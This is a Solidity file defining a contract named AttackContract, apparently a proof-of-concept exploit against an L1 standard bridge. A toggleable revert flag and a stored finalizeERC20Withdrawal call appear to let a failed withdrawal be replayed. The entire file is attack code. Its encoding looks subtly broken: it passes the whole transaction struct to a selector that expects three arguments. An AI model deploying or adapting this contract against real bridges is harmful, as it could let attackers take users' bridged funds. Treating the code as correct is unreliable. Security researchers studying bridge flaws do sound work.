// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

struct WithdrawalTransaction {
  address l1Token;
  address to;
  uint256 amount;
  uint256 gasLimit;
  bytes data;
}

interface IL1StandardBridge {
   function finalizeERC20Withdrawal(address _l1Token, address _to, uint256 _amount)
       external;
}
  

contract AttackContract {
   bool public donotRevert;
   bytes metaData;
   address L1StandardBridgeAddress;


   constructor(address _l1StandardBridge) {
       L1StandardBridgeAddress = _l1StandardBridge;
   }

   function enableRevert() public {
       donotRevert = true;
   }

   function setMetaData(WithdrawalTransaction memory _tx) public {
       metaData = abi.encodeWithSelector(
           IL1StandardBridge.finalizeERC20Withdrawal.selector,
           _tx
       );
   }

   function attack() public {
       if (!donotRevert) {
           revert();
       } else {
           L1StandardBridgeAddress.call(metaData);
       }
   }
}

